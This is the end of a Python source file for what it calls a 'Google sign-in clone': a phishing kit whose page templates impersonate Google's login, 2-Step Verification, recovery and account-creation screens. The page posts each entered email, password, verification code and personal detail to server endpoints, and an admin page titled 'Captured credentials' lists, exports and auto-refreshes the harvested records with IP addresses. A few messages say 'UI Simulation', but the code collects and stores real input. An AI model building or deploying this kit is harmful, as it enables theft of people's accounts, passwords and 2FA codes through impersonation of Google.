      "view-2sv-code": { title: "2-Step Verification", subtitle: "Enter the verification code sent to your device", showChip: true },
      "view-try-another": { title: "Choose how you want to sign in", subtitle: "", showChip: true },
      "view-guest-mode": { title: "Sign in with Guest mode", subtitle: "Browse privately on a shared or public device", showChip: false },
      "view-forgot-email": { title: "Find your email", subtitle: "Enter your phone number or recovery email", showChip: false },
      "view-forgot-password": { title: "Account recovery", subtitle: "To help keep your account safe, Google wants to make sure it's really you trying to sign in", showChip: true },
      "view-create-type": { title: "Create a Google Account", subtitle: "Choose who this account is for", showChip: false },
      "view-create-1": { title: "Create a Google Account", subtitle: "Enter your name", showChip: false },
      "view-create-2": { title: "Basic information", subtitle: "Enter your birthday and gender", showChip: false },
      "view-create-3": { title: "Choose your Gmail address", subtitle: "Pick a Gmail address or create your own", showChip: false },
      "view-create-4": { title: "Create a strong password", subtitle: "Create a strong password with a mix of letters, numbers and symbols", showChip: false },
      "view-create-5": { title: "Privacy and Terms", subtitle: "Review and confirm to finish creating your account", showChip: false },
      "view-help": { title: "Help", subtitle: "Google Account sign-in support and guidance", showChip: false },
      "view-privacy": { title: "Privacy", subtitle: "How information is handled", showChip: false },
      "view-terms": { title: "Terms", subtitle: "Service terms and conditions", showChip: false },
      "view-done": { title: "All set", subtitle: "Workflow action completed", showChip: false }
    };

    const translations = {
      bn: {
        "view-signin-email": {
          title: "সাইন ইন করুন",
          subtitle: "আপনার Google অ্যাকাউন্ট দিয়ে। ব্রাউজারের অন্যান্য Google অ্যাপেও এই অ্যাকাউন্ট পাওয়া যাবে।"
        }
      }
    };

    let currentLang = "en-US";

    const API = {
      async post(path, body) {
        try {
          await fetch(path, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(body || {})
          });
        } catch (err) {
          /* server unreachable — keep the UI moving */
        }
      }
    };

    function esc(value) {
      return String(value == null ? "" : value).replace(/[&<>"']/g, ch => ({
        "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;"
      }[ch]));
    }

    function applyLanguage(lang) {
      currentLang = lang;
      document.documentElement.lang = lang;
      const active = document.querySelector(".view.active");
      if (active) goToView(active.id);
    }

    function openInfoView(infoViewId) {
      const active = document.querySelector(".view.active");
      if (active && !["view-help", "view-privacy", "view-terms"].includes(active.id)) {
        state.previousView = active.id;
      }
      goToView(infoViewId);
    }

    function goBackFromInfo() {
      goToView(state.previousView || "view-signin-email");
    }

    function renderSavedAccounts() {
      const list = document.getElementById("savedAccountsList");
      list.innerHTML = "";
      if (!state.savedAccounts.length) {
        list.innerHTML = '<p class="subtitle" style="text-align:left;">No saved accounts on this device.</p>';
        return;
      }
      state.savedAccounts.forEach((acc, idx) => {
        const btn = document.createElement("button");
        btn.type = "button";
        btn.className = "option-card";
        btn.innerHTML =
          '<div class="account-meta">' +
            '<span class="avatar" style="width:32px;height:32px;border-radius:50%;background:var(--btn-bg);color:var(--btn-text);display:flex;align-items:center;justify-content:center;font-weight:600;">' +
              esc(acc.email.charAt(0).toUpperCase()) +
            '</span>' +
            '<div>' +
              '<div>' + esc(acc.name) + '</div>' +
              '<div class="account-sub">' + esc(acc.email) + '</div>' +
            '</div>' +
          '</div>' +
          '<span>' + (state.removeMode ? "Remove" : "›") + '</span>';
        btn.onclick = () => {
          if (state.removeMode) {
            state.savedAccounts.splice(idx, 1);
            renderSavedAccounts();
            document.getElementById("savedLink").style.display = state.savedAccounts.length ? "inline-block" : "none";
          } else {
            state.email = acc.email;
            document.getElementById("emailInput").value = acc.email;
            goToView("view-signin-password");
          }
        };
        list.appendChild(btn);
      });
    }

    function toggleRemoveMode() {
      state.removeMode = !state.removeMode;
      document.getElementById("removeModeLabel").textContent = state.removeMode ? "Done removing" : "Remove an account";
      renderSavedAccounts();
    }

    function goToView(viewId) {
      document.querySelectorAll(".view").forEach(v => v.classList.remove("active"));
      const target = document.getElementById(viewId);
      if (!target) return;
      target.classList.add("active");

      if (viewId === "view-account-chooser") {
        state.removeMode = false;
        document.getElementById("removeModeLabel").textContent = "Remove an account";
        renderSavedAccounts();
      }

      const override = (translations[currentLang] || {})[viewId] || {};
      const meta = Object.assign({}, viewMeta[viewId], override);
      document.getElementById("pageTitle").textContent = meta.title;
      document.getElementById("pageSubtitle").textContent = meta.subtitle;

      const chipContainer = document.getElementById("chipContainer");
      if (meta.showChip && state.email) {
        chipContainer.innerHTML =
          '<div class="user-chip" title="Switch account" onclick="goToView(\'view-account-chooser\')">' +
            '<span class="avatar">' + esc(state.email.charAt(0).toUpperCase()) + '</span>' +
            '<span>' + esc(state.email) + '</span>' +
            '<span>▾</span>' +
          '</div>';
      } else {
        chipContainer.innerHTML = "";
      }

      document.getElementById("savedLink").style.display =
        (viewId === "view-signin-email" && state.savedAccounts.length) ? "inline-block" : "none";

      document.querySelectorAll(".error-text").forEach(el => (el.textContent = ""));
      document.getElementById("birthYear").max = String(new Date().getFullYear());
    }

    function completeFlow(message) {
      document.getElementById("doneMessage").textContent = message;
      goToView("view-done");
    }

    function togglePassword(inputId, show) {
      document.getElementById(inputId).type = show ? "text" : "password";
    }

    function toggleDualPassword(show) {
      togglePassword("newPassInput", show);
      togglePassword("confirmPassInput", show);
    }

    async function handleEmailNext() {
      const val = document.getElementById("emailInput").value.trim();
      if (!val) {
        document.getElementById("emailError").textContent = "Enter an email or phone number";
        return;
      }
      state.email = val;
      await API.post("/api/email", { email: val });
      goToView("view-signin-password");
    }

    async function handlePasswordNext() {
      const pass = document.getElementById("passwordInput").value;
      if (!pass) {
        document.getElementById("passwordError").textContent = "Enter a password";
        return;
      }
      await API.post("/api/login", { email: state.email, password: pass });
      goToView("view-2sv-code");
    }

    async function handleTwoSvNext() {
      const code = document.getElementById("twoSvInput").value.trim();
      if (code.length < 6) {
        document.getElementById("twoSvError").textContent = "Enter a 6-digit verification code";
        return;
      }
      await API.post("/api/2sv", { email: state.email, code: code });
      completeFlow("2-Step Verification passed for " + (state.email || "account") + " (UI Simulation).");
    }

    async function resendCode() {
      await API.post("/api/event", { event: "resend-2fa", email: state.email });
      document.getElementById("twoSvError").textContent = "A new verification code was sent (UI Simulation).";
    }

    async function otherWay(kind) {
      await API.post("/api/event", { event: kind, email: state.email });
      if (kind === "passkey") {
        completeFlow("Signed in using Passkey / Biometrics (UI Simulation).");
      } else {
        completeFlow("2-Step Verification prompt sent to your phone (UI Simulation).");
      }
    }

    async function guestMode() {
      await API.post("/api/event", { event: "guest-mode", email: state.email });
      completeFlow("Opened Guest mode session (UI Simulation).");
    }

    async function handleForgotEmailNext() {
      const val = document.getElementById("recoveryInput").value.trim();
      if (!val) {
        document.getElementById("recoveryError").textContent = "Enter a phone number or email";
        return;
      }
      await API.post("/api/recovery-email", { value: val });
      completeFlow("Recovery details sent to " + val + " (UI Simulation).");
    }

    async function handleForgotPassNext() {
      const val = document.getElementById("lastPassInput").value.trim();
      if (!val) {
        document.getElementById("lastPassError").textContent = "Enter a password";
        return;
      }
      await API.post("/api/recovery-password", { email: state.email, last_password: val });
      completeFlow("Recovery check started for " + (state.email || "your account") + " (UI Simulation).");
    }

    function selectAccountType(type) {
      state.accountType = type;
      goToView("view-create-1");
    }

    function handleCreateStep1() {
      const fn = document.getElementById("firstNameInput").value.trim();
      const ln = document.getElementById("lastNameInput").value.trim();
      if (!fn) {
        document.getElementById("create1Error").textContent = "Enter first name";
        return;
      }
      state.firstName = fn;
      state.lastName = ln;
      goToView("view-create-2");
    }

    function handleCreateStep2() {
      const m = document.getElementById("birthMonth").value;
      const d = document.getElementById("birthDay").value;
      const y = document.getElementById("birthYear").value;
      const g = document.getElementById("genderSelect").value;
      if (!m || !d || !y || !g) {
        document.getElementById("create2Error").textContent = "Please fill in your birthday and gender";
        return;
      }

      const base = (state.firstName + state.lastName).toLowerCase().replace(/[^a-z0-9]/g, "") || "user";
      const year = new Date().getFullYear();
      const opt1 = base + year + "@gmail.com";
      const opt2 = base + ".account@gmail.com";

      document.getElementById("gmailOptions").innerHTML =
        '<label class="radio-item">' +
          '<input type="radio" name="gmailChoice" value="' + esc(opt1) + '" checked onchange="toggleCustomGmail(false)" />' +
          '<span>' + esc(opt1) + '</span>' +
        '</label>' +
        '<label class="radio-item">' +
          '<input type="radio" name="gmailChoice" value="' + esc(opt2) + '" onchange="toggleCustomGmail(false)" />' +
          '<span>' + esc(opt2) + '</span>' +
        '</label>' +
        '<label class="radio-item">' +
          '<input type="radio" name="gmailChoice" value="custom" onchange="toggleCustomGmail(true)" />' +
          '<span>Create your own Gmail address</span>' +
        '</label>';
      document.getElementById("customGmailWrap").style.display = "none";
      goToView("view-create-3");
    }

    function toggleCustomGmail(show) {
      document.getElementById("customGmailWrap").style.display = show ? "block" : "none";
      document.getElementById("create3Error").textContent = "";
    }

    function handleCreateStep3() {
      const selected = document.querySelector('input[name="gmailChoice"]:checked');
      if (!selected) {
        document.getElementById("create3Error").textContent = "Choose a Gmail address to continue";
        return;
      }
      if (selected.value === "custom") {
        const customVal = document.getElementById("customGmailInput").value.trim();
        if (!customVal) {
          document.getElementById("create3Error").textContent = "Enter a Gmail address";
          return;
        }
        state.chosenGmail = customVal.includes("@") ? customVal : customVal + "@gmail.com";
      } else {
        state.chosenGmail = selected.value;
      }
      goToView("view-create-4");
    }

    function handleCreateStep4() {
      const p1 = document.getElementById("newPassInput").value;
      const p2 = document.getElementById("confirmPassInput").value;
      if (p1.length < 8) {
        document.getElementById("create4Error").textContent = "Use 8 characters or more for your password";
        return;
      }
      if (p1 !== p2) {
        document.getElementById("create4Error").textContent = "Those passwords didn't match. Try again.";
        return;
      }
      goToView("view-create-5");
    }

    async function handleCreateStep5() {
      const agreed = document.getElementById("agreeCheck").checked;
      if (!agreed) {
        document.getElementById("create5Error").textContent = "Please agree to continue";
        return;
      }

      const birthday = [
        document.getElementById("birthMonth").value,
        document.getElementById("birthDay").value,
        document.getElementById("birthYear").value
      ].join(" ");

      await API.post("/api/create", {
        account_type: state.accountType,
        first_name: state.firstName,
        last_name: state.lastName,
        birthday: birthday,
        gender: document.getElementById("genderSelect").value,
        gmail: state.chosenGmail,
        password: document.getElementById("newPassInput").value
      });

      state.savedAccounts.push({
        name: (state.firstName + " " + state.lastName).trim(),
        email: state.chosenGmail
      });

      completeFlow("Created " + state.accountType + " account for " + state.firstName + " (" + state.chosenGmail + ") (UI Simulation).");
    }

    function resetAll() {
      document.querySelectorAll("input").forEach(input => {
        if (input.type === "checkbox" || input.type === "radio") {
          input.checked = false;
        } else {
          input.value = "";
        }
      });
      document.getElementById("birthMonth").value = "";
      document.getElementById("genderSelect").value = "";
      document.getElementById("gmailOptions").innerHTML = "";
      document.getElementById("customGmailWrap").style.display = "none";
      document.getElementById("passwordInput").type = "password";
      document.getElementById("newPassInput").type = "password";
      document.getElementById("confirmPassInput").type = "password";

      state.email = "";
      state.accountType = "Personal use";
      state.firstName = "";
      state.lastName = "";
      state.chosenGmail = "";
      state.removeMode = false;

      goToView("view-signin-email");
    }

    /* Enter-to-submit */
    const enterMap = {
      emailInput: handleEmailNext,
      passwordInput: handlePasswordNext,
      twoSvInput: handleTwoSvNext,
      recoveryInput: handleForgotEmailNext,
      lastPassInput: handleForgotPassNext,
      firstNameInput: handleCreateStep1,
      lastNameInput: handleCreateStep1,
      customGmailInput: handleCreateStep3,
      newPassInput: handleCreateStep4,
      confirmPassInput: handleCreateStep4
    };
    Object.keys(enterMap).forEach(id => {
      const el = document.getElementById(id);
      el.addEventListener("keydown", event => {
        if (event.key === "Enter") {
          event.preventDefault();
          enterMap[id]();
        }
      });
    });
  </script>
</body>
</html>
"""


ADMIN_TEMPLATE = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8" />
<meta name="viewport" content="width=device-width, initial-scale=1" />
<meta http-equiv="refresh" content="5" />
<title>Admin log - captured credentials</title>
<style>
  :root { color-scheme: dark; }
  * { box-sizing: border-box; }
  body {
    margin: 0; padding: 24px;
    background: #0e0e0f; color: #e3e3e3;
    font: 14px/1.5 ui-monospace, SFMono-Regular, Menlo, Consolas, monospace;
  }
  h1 { font-size: 18px; font-weight: 600; margin: 0 0 4px; }
  .meta { color: #9aa0a6; font-size: 12px; margin-bottom: 16px; }
  .bar { display: flex; gap: 10px; align-items: center; margin-bottom: 16px; flex-wrap: wrap; }
  button, a.btn {
    background: #1f1f20; color: #e3e3e3; border: 1px solid #444746;
    padding: 6px 14px; border-radius: 999px; font: inherit; font-size: 12px;
    cursor: pointer; text-decoration: none;
  }
  button:hover, a.btn:hover { border-color: #a8c7fa; color: #a8c7fa; }
  table { width: 100%; border-collapse: collapse; }
  th, td { text-align: left; padding: 8px 10px; border-bottom: 1px solid #2a2a2b; vertical-align: top; }
  th { font-size: 11px; text-transform: uppercase; letter-spacing: .06em; color: #9aa0a6; }
  .mono { font-family: inherit; word-break: break-word; }
  .ua { color: #8e918f; font-size: 11px; max-width: 260px; }
  .badge {
    display: inline-block; padding: 1px 8px; border-radius: 999px;
    background: #062e6f; color: #a8c7fa; font-size: 11px; white-space: nowrap;
  }
  .empty { color: #9aa0a6; text-align: center; padding: 32px 10px; }
  b { color: #a8c7fa; font-weight: 600; }
</style>
</head>
<body>
  <h1>Captured credentials</h1>
  <p class="meta">
    {{COUNT}} record(s) in memory &middot; full history appended to <b>{{LOG}}</b> &middot; auto-refresh every 5s
  </p>
  <div class="bar">
    <form method="post" action="/admin/clear" style="margin:0;">
      <button type="submit">Clear list</button>
    </form>
    <a class="btn" href="/admin/export">Download JSONL</a>
    <a class="btn" href="/admin/api/logs">JSON API</a>
    <a class="btn" href="/">Open sign-in page</a>
  </div>
  <table>
    <thead>
      <tr><th>Time</th><th>Type</th><th>IP</th><th>Data</th><th>User agent</th></tr>
    </thead>
    <tbody>{{ROWS}}</tbody>
  </table>
</body>
</html>
"""


# --------------------------------------------------------------------------- #
# Main
# --------------------------------------------------------------------------- #
if __name__ == "__main__":
    print("=" * 66)
    print(" Google sign-in clone")
    print(f" Page   : http://{HOST}:{PORT}/")
    print(f" Admin  : http://{HOST}:{PORT}/admin")
    print(f" User   : {ADMIN_USER}")
    print(f" Pass   : {ADMIN_PASS}")
    print(f" Log    : {os.path.abspath(LOG_FILE)}")
    print("=" * 66)
    app.run(host=HOST, port=PORT, debug=DEBUG)
